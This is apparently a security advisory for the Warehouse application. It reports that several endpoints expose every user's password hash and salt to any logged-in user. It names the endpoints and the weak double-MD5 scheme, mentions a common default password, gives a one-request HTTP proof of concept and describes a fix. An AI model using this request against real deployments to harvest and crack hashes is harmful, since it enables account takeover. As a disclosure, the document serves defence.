# Warehouse — Password Hash / Salt Leak (WH-VULN-005)

| Field | Value |
|-------|-------|
| Vendor | yeqifu |
| Product | Warehouse |
| Version | 0.0.1-SNAPSHOT |
| Type | Information Disclosure |
| CWE | CWE-200 |
| Auth | Any logged-in user |

## Summary

APIs serialize full `User` objects including `pwd` and `salt`. Cache dump APIs do the same.

## Endpoints

```
GET /user/loadAllUser
GET /user/getNowUser
GET /cache/loadAllCache
```

Hashing: Shiro MD5, 2 iterations — `MD5(MD5(password+salt))`. Default password often `123456`.

## PoC

```http
GET /user/loadAllUser?page=1&limit=10 HTTP/1.1
Host: TARGET
Cookie: JSESSIONID=VALID_SESSION
Accept: application/json, text/plain, */*
Connection: close


```

Expected: each user row includes `"pwd"` and `"salt"`.

## Impact

Offline cracking of all leaked hashes (weak KDF).

## Fix

`@JsonIgnore` on `pwd`/`salt`, or use DTOs. Lock cache admin APIs to super admins.

## References

- `POC_VERIFICATION_REPORT.md` §5

## Evidence (auto-captured)

![WH-VULN-005-loadAllUser.png](./screenshots/WH-VULN-005-loadAllUser.png)
